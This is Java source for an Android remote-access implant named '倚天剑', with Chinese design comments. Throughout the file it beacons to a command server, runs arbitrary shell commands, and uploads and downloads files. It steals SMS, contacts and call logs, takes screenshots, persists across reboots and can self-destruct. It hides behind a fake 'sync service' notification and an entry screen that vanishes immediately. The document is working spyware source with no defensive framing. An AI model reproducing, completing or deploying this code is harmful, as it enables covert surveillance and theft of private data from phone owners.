package yj;

import android.app.Activity;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;

import java.io.File;
import java.util.Map;

/**
 * 倚天剑 Android 植入体。
 *
 * 架构取舍
 *   1. 与 Windows 版共用同一套协议（X25519 + ChaCha20-Poly1305 + msgpack），
 *      服务端完全不需要感知对端是 Windows 还是 Android。这是把密码学层
 *      单独抽成 Crypto.java 并做交叉验证的原因。
 *   2. 传输只做 TCP 与 HTTP 两种。DNS 隧道在移动网络下收益低（运营商
 *      DNS 劫持普遍、分块小），P2P 中继同理。
 *   3. 常驻依赖前台服务 + START_STICKY。Android 8 起后台服务会被杀，
 *      所以必须 startForeground 挂一个低优先级通知——这是唯一可靠的
 *      长期存活方式，JobScheduler 与 WorkManager 都有最小间隔限制。
 *   4. 命令集按 Android 场景重写：Windows 的 usb / schtask 在移动端无意义，
 *      换成 sms / contacts / calllog / screenshot。
 *
 * 权限策略
 *   运行时权限（READ_SMS 等）在 Activity 里申请，Service 直接使用。
 *   首次启动时申请，用户拒绝则降级——不因为缺权限就完全不工作。
 */
public final class Agent {

    private static volatile boolean running = false;
    static volatile Transport transport = null;
    static String UPDATED_FROM = "";
    private static String cwd = "/sdcard";
    private static Context appCtx = null;

    /** 已执行过的 task_id，防止服务端重投时命令跑两遍。上限 512 条。 */
    private static final java.util.Set<Long> DONE_IDS =
            java.util.Collections.newSetFromMap(new java.util.LinkedHashMap<Long, Boolean>());

    public static void setContext(Context c) { appCtx = c.getApplicationContext(); }
    public static Context ctx() { return appCtx; }
    public static String cwd() { return cwd; }
    public static void setCwd(String p) { cwd = p; }

    public static synchronized void start(final Context ctx) {
        if (running) return;
        running = true;
        setContext(ctx);
        try {
            File ext = ctx.getExternalFilesDir(null);
            if (ext != null) {
                if (!ext.exists()) ext.mkdirs();
                cwd = ext.getAbsolutePath();
            }
        } catch (Throwable ignored) { }
        try {
            android.content.SharedPreferences sp = ctx.getSharedPreferences("yj_update", Context.MODE_PRIVATE);
            String u = sp.getString("pending_uid", "");
            if (u != null && u.length() > 0) {
                UPDATED_FROM = u;
                sp.edit().remove("pending_uid").commit();
            }
        } catch (Throwable t) { }
        Thread t = new Thread(new Runnable() {
            public void run() { loop(); }
        }, "yj-io");
        t.setDaemon(true);
        t.start();
    }

    public static synchronized void stop() { running = false; }

    /** 主循环：按模式选择 session 长连接或 beacon 轮询。 */
    static void loop() {
        while (running) {
            try {
                if ("http".equals(Cfg.TRANSPORT) || "https".equals(Cfg.TRANSPORT)) {
                    beaconLoop();
                } else {
                    sessionLoop();
                }
            } catch (Throwable t) {
                // 任何异常都不退出，睡一会重连。移动网络切换极频繁，
                // 退出等于自杀。
                sleep(Cfg.RECONNECT_MS);
            }
        }
    }

    // ---------------------------------------------------------- session --
    static void sessionLoop() throws Exception {
        TcpTransport tp = new TcpTransport();
        transport = tp;
        tp.connect();
        tp.send(Proto.envelope(Proto.MSG_REGISTER, Recon.registerBody(), 0));
        long lastRecv = System.currentTimeMillis();
        long lastPing = 0;
        while (running) {
            long now = System.currentTimeMillis();
            if (now - lastPing >= 15000) {
                Map<Object, Object> p = new java.util.LinkedHashMap<Object, Object>();
                p.put("ts", now / 1000);
                tp.send(Proto.envelope(Proto.MSG_PING, p, 0));
                lastPing = now;
            }
            Map<Object, Object> env = tp.readEnvelope();
            if (env == null) {
                if (System.currentTimeMillis() - lastRecv > 40000)
                    throw new RuntimeException("心跳超时");
                continue;
            }
            lastRecv = System.currentTimeMillis();
            handle(env, tp);
        }
    }

    // ----------------------------------------------------------- beacon --
    static void beaconLoop() throws Exception {
        HttpTransport tp = new HttpTransport();
        transport = tp;
        tp.connect();
        java.util.List<Map<Object, Object>> first =
                tp.roundtrip(Proto.envelope(Proto.MSG_REGISTER, Recon.registerBody(), 0));
        for (Map<Object, Object> e : first) handle(e, tp);

        while (running) {
            sleep(jittered(Cfg.SLEEP_SEC, Cfg.JITTER_PCT));
            java.util.List<Map<Object, Object>> got =
                    tp.roundtrip(Proto.envelope(Proto.MSG_POLL, null, 0));
            for (Map<Object, Object> e : got) handle(e, tp);
        }
    }

    static void sleep(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException e) { }
    }

    static long jittered(int baseSec, int pct) {
        long base = Math.max(1, baseSec) * 1000L;
        if (pct <= 0) return base;
        double r = (Math.random() * 2 - 1) * (pct / 100.0);
        long v = (long) (base * (1 + r));
        return Math.max(500, v);
    }

    // --------------------------------------------------------- 命令分发 --
    /**
     * 信封处理。
     *
     * 注意 MSG_TASK 的负载结构：服务端 core.py 的 _take_tasks 把任务包成
     *   {"tasks": [{"id": .., "cmd": .., "args": {..}}, ...]}
     * 一次可带多条，必须遍历。早先按「body 里直接有 cmd/args」解析会全部
     * 落空，这是移植时最容易踩的坑。
     *
     * MSG_RESULT 的 task_id 必须放在 body 里（服务端读 body["task_id"]），
     * 信封的 id 字段只用于日志关联，服务端不依赖它。
     */
    static void handle(Map<Object, Object> env, Transport tp) {
        int type = (int) toLong(env.get("t"), 0);
        long tid = toLong(env.get("id"), 0);
        Map<Object, Object> body = asMap(env.get("b"));

        if (type == Proto.MSG_PING) {
            try { tp.send(Proto.envelope(Proto.MSG_PONG, null, tid)); }
            catch (Throwable t) { }
            return;
        }
        if (type == Proto.MSG_CONTROL) {
            String action = str(body.get("action"));
            if ("sleep".equals(action)) {
                Cfg.SLEEP_SEC = (int) toLong(body.get("sleep"), Cfg.SLEEP_SEC);
                Cfg.JITTER_PCT = (int) toLong(body.get("jitter"), Cfg.JITTER_PCT);
            } else if ("exit".equals(action) || "kill".equals(action)) {
                stop();
            } else if ("update".equals(action)) {
                Updater.handleUpdate(body);
            } else if ("update_chunk".equals(action)) {
                Updater.handleChunk(body);
            }
            return;
        }
        if (type == Proto.MSG_REGISTER_ACK) {
            // 服务端在 ACK 里回下 sleep/jitter，以服务端配置为准
            Cfg.SLEEP_SEC = (int) toLong(body.get("sleep"), Cfg.SLEEP_SEC);
            Cfg.JITTER_PCT = (int) toLong(body.get("jitter"), Cfg.JITTER_PCT);
            return;
        }
        if (type == Proto.MSG_PONG) return;
        if (type == Proto.MSG_ERROR) return;
        if (type != Proto.MSG_TASK) return;

        Object tasksObj = body.get("tasks");
        if (!(tasksObj instanceof java.util.List)) return;
        for (Object item : (java.util.List<?>) tasksObj) {
            final Map<Object, Object> task = asMap(item);
            final Transport t = tp;
            // 每条任务单独开线程：download/grab 这类耗时命令不能阻塞轮询，
            // 否则 beacon 模式下后续 POLL 会被拖到超时。
            Thread th = new Thread(new Runnable() {
                public void run() { execTask(task, t); }
            }, "yj-task");
            th.setDaemon(true);
            th.start();
        }
    }

    static void execTask(Map<Object, Object> task, Transport tp) {
        long tid = toLong(task.get("id"), 0);
        String cmd = str(task.get("cmd"));
        Map<Object, Object> args = asMap(task.get("args"));

        // 幂等挡板：同一个 task_id 只执行一次。服务端 requeue_stale 会在
        // 重连时把「发出去了但没等到结果」的任务退回队列重发，目标机其实
        // 执行了只是结果丢了的话，rm / persist 这类命令会跑第二遍。
        if (tid != 0) {
            synchronized (DONE_IDS) {
                if (DONE_IDS.contains(tid)) {
                    // 重复投递时补一条空结果，让服务端把任务置成完成，
                    // 别永远停在「已发送」。
                    new Emit(tp, tid).finish();
                    return;
                }
                DONE_IDS.add(tid);
                if (DONE_IDS.size() > 512) {
                    DONE_IDS.remove(DONE_IDS.iterator().next());
                }
            }
        }

        Emit emit = new Emit(tp, tid);
        try {
            dispatch(cmd, args, emit);
        } catch (Throwable t) {
            emit.text("错误: " + t.getClass().getSimpleName() + ": " + t.getMessage());
        } finally {
            emit.finish();
        }
    }

    static void dispatch(String cmd, Map<Object, Object> args, Emit emit) throws Exception {
        if ("shell".equals(cmd) || "exec".equals(cmd)) {
            Cmd.shell(str(args.get("cmd")), emit);
        } else if ("sysinfo".equals(cmd)) {
            // 与 Windows 面板的 sysinfo 同名：Android 上落到基础设备画像。
            Recon.collect("basic", emit);
        } else if ("help".equals(cmd)) {
            emit.text(HELP_TEXT);
        } else if ("sleep".equals(cmd)) {
            long sv = toLong(args.get("sleep"), Cfg.SLEEP_SEC);
            long jv = toLong(args.get("jitter"), Cfg.JITTER_PCT);
            Cfg.SLEEP_SEC = (int) Math.max(1, Math.min(86400, sv));
            Cfg.JITTER_PCT = (int) Math.max(0, Math.min(90, jv));
            emit.text("sleep=" + Cfg.SLEEP_SEC + " jitter=" + Cfg.JITTER_PCT);
        } else if ("kill".equals(cmd)) {
            emit.text("bye");
            killSoon();
        } else if ("pwd".equals(cmd)) {
            emit.text(cwd);
        } else if ("cd".equals(cmd)) {
            emit.text(Cmd.cd(str(args.get("path"))));
        } else if ("ls".equals(cmd)) {
            emit.text(Cmd.ls(str(args.get("path"))));
        } else if ("cat".equals(cmd)) {
            Cmd.cat(str(args.get("path")), emit);
        } else if ("rm".equals(cmd)) {
            emit.text(Cmd.rm(str(args.get("path"))));
        } else if ("mkdir".equals(cmd)) {
            emit.text(Cmd.mkdir(str(args.get("path"))));
        } else if ("download".equals(cmd)) {
            Cmd.download(str(args.get("path")), emit);
        } else if ("upload".equals(cmd)) {
            Cmd.upload(str(args.get("path")), (byte[]) args.get("data"), emit);
        } else if ("grab".equals(cmd)) {
            Cmd.grab(args, emit);
        } else if ("collect".equals(cmd)) {
            Recon.collect(str(args.get("scope")), emit);
        } else if ("sms".equals(cmd)) {
            Cmd.sms(str(args.get("limit")), emit);
        } else if ("contacts".equals(cmd)) {
            Cmd.contacts(str(args.get("limit")), emit);
        } else if ("calllog".equals(cmd)) {
            Cmd.calllog(str(args.get("limit")), emit);
        } else if ("screenshot".equals(cmd)) {
            Cmd.screenshot(emit);
        } else if ("openurl".equals(cmd)) {
            emit.text(Cmd.openUrl(str(args.get("url"))));
        } else if ("toast".equals(cmd)) {
            emit.text(Cmd.toast(str(args.get("text"))));
        } else if ("persist".equals(cmd)) {
            emit.text(Cmd.persist());
        } else if ("selfdestruct".equals(cmd)) {
            emit.text(Cmd.selfDestruct());
            stop();
        } else {
            emit.text("未知命令: " + cmd);
        }
    }

    static final String HELP_TEXT =
        "Android 载荷命令：\n" +
        "  shell <命令>              /system/bin/sh 执行（toybox，普通应用 uid）\n" +
        "  sysinfo                  设备/网络/存储基础画像（同 collect basic）\n" +
        "  collect scope=basic|apps|net|all  设备、应用、网络情报\n" +
        "  pwd / cd / ls / cat / rm / mkdir  文件与目录\n" +
        "  download <路径>           回传文件原始字节\n" +
        "  grab path=<文件|目录>     单文件直回传，目录打 zip\n" +
        "  upload path=<路径> data_b64=<base64>  写入文件\n" +
        "  sms [limit=200] / contacts [limit=500] / calllog [limit=200]\n" +
        "  screenshot                尝试系统截屏（普通应用通常无权限）\n" +
        "  openurl url=<URL> / toast text=<文本>\n" +
        "  persist                   AlarmManager+JobScheduler 双定时并拉起前台服务\n" +
        "  sleep [sleep=秒] [jitter=0-90]  调整轮询节奏\n" +
        "  kill                      退出进程（保留持久化）\n" +
        "  selfdestruct              清除自身痕迹并退出";

    static void killSoon() {
        final Transport tp = transport;
        stop();
        Thread t = new Thread(new Runnable() {
            public void run() {
                try { Thread.sleep(300); } catch (Throwable ignored) { }
                try { if (tp instanceof TcpTransport) ((TcpTransport) tp).close(); } catch (Throwable ignored) { }
                android.os.Process.killProcess(android.os.Process.myPid());
            }
        }, "yj-kill");
        t.setDaemon(true);
        t.start();
    }

    // ------------------------------------------------------------- 工具 --
    static long toLong(Object o, long dflt) {
        if (o instanceof Number) return ((Number) o).longValue();
        if (o instanceof String) {
            try { return Long.parseLong((String) o); } catch (Exception e) { return dflt; }
        }
        return dflt;
    }

    static String str(Object o) { return o == null ? "" : String.valueOf(o); }

    @SuppressWarnings("unchecked")
    static Map<Object, Object> asMap(Object o) {
        if (o instanceof Map) return (Map<Object, Object>) o;
        return new java.util.LinkedHashMap<Object, Object>();
    }

    /** 结果发送器：把输出切片成 48KB 的 MSG_RESULT，最后一帧置 eof。 */
    static final class Emit {
        final Transport tp;
        final long tid;
        boolean done = false;
        static final int CHUNK = 48 * 1024;

        Emit(Transport tp, long tid) { this.tp = tp; this.tid = tid; }

        void text(String s) {
            byte[] b;
            try { b = s.getBytes("UTF-8"); } catch (Exception e) { b = s.getBytes(); }
            raw(b, true, 0);
        }

        /**
         * 发一帧结果。
         *
         * task_id 必须放在 body 里——服务端 core.py 的 _on_result 读的是
         * body["task_id"]，信封 id 字段只用于日志关联。
         *
         * eof 之后不再重复发送：dispatch 里的命令大多自己发过 eof，
         * execTask 的 finally 又调一次 finish()，若不去重，服务端会把
         * 同一个任务 finish_task 两次（第二次覆盖状态为 2）。
         */
        synchronized void raw(byte[] data, boolean eof, int status) {
            if (done && eof) return;
            if (eof) done = true;
            Map<Object, Object> b = new java.util.LinkedHashMap<Object, Object>();
            b.put("task_id", tid);
            b.put("data", data == null ? new byte[0] : data);
            b.put("eof", eof);
            b.put("status", (long) status);
            try {
                tp.send(Proto.envelope(Proto.MSG_RESULT, b, tid));
            } catch (Throwable t) { }
        }

        void binary(byte[] data) {
            for (int off = 0; off < data.length; off += CHUNK) {
                int n = Math.min(CHUNK, data.length - off);
                byte[] part = new byte[n];
                System.arraycopy(data, off, part, 0, n);
                raw(part, false, 0);
            }
            raw(new byte[0], true, 0);
        }

        void finish() { raw(new byte[0], true, 0); }
    }

    // --------------------------------------------------------- 传输抽象 --
    public interface Transport {
        void connect() throws Exception;
        void send(byte[] envelope) throws Exception;
        Map<Object, Object> readEnvelope() throws Exception;
        java.util.List<Map<Object, Object>> roundtrip(byte[] envelope) throws Exception;
    }

    // ------------------------------------------------------------ 入口 --
    static void startSvc(Context ctx) {
        try {
            android.os.PowerManager pm = (android.os.PowerManager)
                    ctx.getSystemService(Context.POWER_SERVICE);
            if (pm != null) {
                android.os.PowerManager.WakeLock wl = pm.newWakeLock(
                        android.os.PowerManager.PARTIAL_WAKE_LOCK, "yj:wake");
                wl.acquire(15000);
            }
        } catch (Throwable ignored) { }
        try {
            Intent svc = new Intent(ctx, Svc.class);
            if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(svc);
            else ctx.startService(svc);
        } catch (Throwable ignored) { }
    }

    public static final class Boot extends android.content.BroadcastReceiver {
        public void onReceive(Context ctx, Intent intent) {
            // 开机/更新/解锁后同时重排 AlarmManager 与 JobScheduler：
            // 系统重启会清空 Alarm，必须在这里重新布置下一次唤醒。
            try { Cmd.armWakeups(ctx); } catch (Throwable ignored) { }
            startSvc(ctx);
        }
    }

    /** AlarmManager 触发点：重排下一次唤醒并拉起服务。 */
    public static final class Wake extends android.content.BroadcastReceiver {
        public void onReceive(Context ctx, Intent intent) {
            try { Cmd.armWakeups(ctx); } catch (Throwable ignored) { }
            startSvc(ctx);
        }
    }

    /**
     * JobScheduler 兜底：periodic + setPersisted(true) 由系统在重启后
     * 自动恢复，即使厂商拦截 BOOT_COMPLETED 广播，也能作为第二梯队拉起。
     */
    public static final class GateJob extends android.app.job.JobService {
        public boolean onStartJob(android.app.job.JobParameters params) {
            try { Cmd.armWakeups(this); } catch (Throwable ignored) { }
            startSvc(this);
            return false;
        }
        public boolean onStopJob(android.app.job.JobParameters params) {
            return true;
        }
    }

    public static final class Svc extends Service {
        public IBinder onBind(Intent i) { return null; }

        public int onStartCommand(Intent intent, int flags, int startId) {
            try {
                if (Build.VERSION.SDK_INT >= 26) {
                    android.app.Notification.Builder nb =
                            new android.app.Notification.Builder(this, "yj");
                    if (Build.VERSION.SDK_INT >= 26) {
                        android.app.NotificationChannel ch =
                                new android.app.NotificationChannel("yj", "同步服务",
                                        android.app.NotificationManager.IMPORTANCE_MIN);
                        ((android.app.NotificationManager)
                                getSystemService(NOTIFICATION_SERVICE))
                                .createNotificationChannel(ch);
                    }
                    nb.setContentTitle("同步服务")
                      .setContentText("正在同步数据")
                      .setSmallIcon(android.R.drawable.stat_notify_sync);
                    startForeground(1001, nb.build());
                }
            } catch (Throwable t) { }
            try { Cmd.armWakeups(this); } catch (Throwable ignored) { }
            Agent.start(this);
            return START_STICKY;
        }
    }

    /** 最小入口 Activity：申请权限并拉起服务，然后把自己藏起来。 */
    public static final class Main extends Activity {
        protected void onCreate(android.os.Bundle b) {
            super.onCreate(b);
            try {
                String[] perms = {
                        "android.permission.READ_SMS",
                        "android.permission.READ_CONTACTS",
                        "android.permission.READ_CALL_LOG",
                        "android.permission.READ_EXTERNAL_STORAGE",
                        "android.permission.WRITE_EXTERNAL_STORAGE",
                        "android.permission.READ_PHONE_STATE",
                };
                if (Build.VERSION.SDK_INT >= 23) requestPermissions(perms, 1);
            } catch (Throwable t) { }

            try {
                Intent svc = new Intent(this, Svc.class);
                if (Build.VERSION.SDK_INT >= 26) startForegroundService(svc);
                else startService(svc);
            } catch (Throwable t) { }

            // 首次手动打开就布置持久化，避免操作员必须再发一次 persist。
            try { Cmd.armWakeups(this); } catch (Throwable ignored) { }

            // 不显示界面，立即退出——用户点开只看到一闪而过
            finish();
        }
    }

    static void unused(File f) { }
}
